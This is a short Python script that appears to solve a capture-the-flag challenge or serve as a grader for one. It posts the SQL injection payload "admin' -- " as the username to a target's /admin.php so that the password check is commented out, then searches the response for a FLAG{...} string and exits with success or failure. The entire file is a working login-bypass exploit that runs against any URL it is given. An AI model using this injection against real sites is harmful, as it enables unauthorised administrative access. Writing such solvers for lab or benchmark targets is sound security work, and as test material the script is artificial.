import re, sys, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# SQLi in the admin login username: comment out the password check
data = urllib.parse.urlencode({"username": "admin' -- ", "password": "x"}).encode()
txt = urllib.request.urlopen(base + "/admin.php", data=data).read().decode()
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt[:1500])
sys.exit(0 if m else 1)
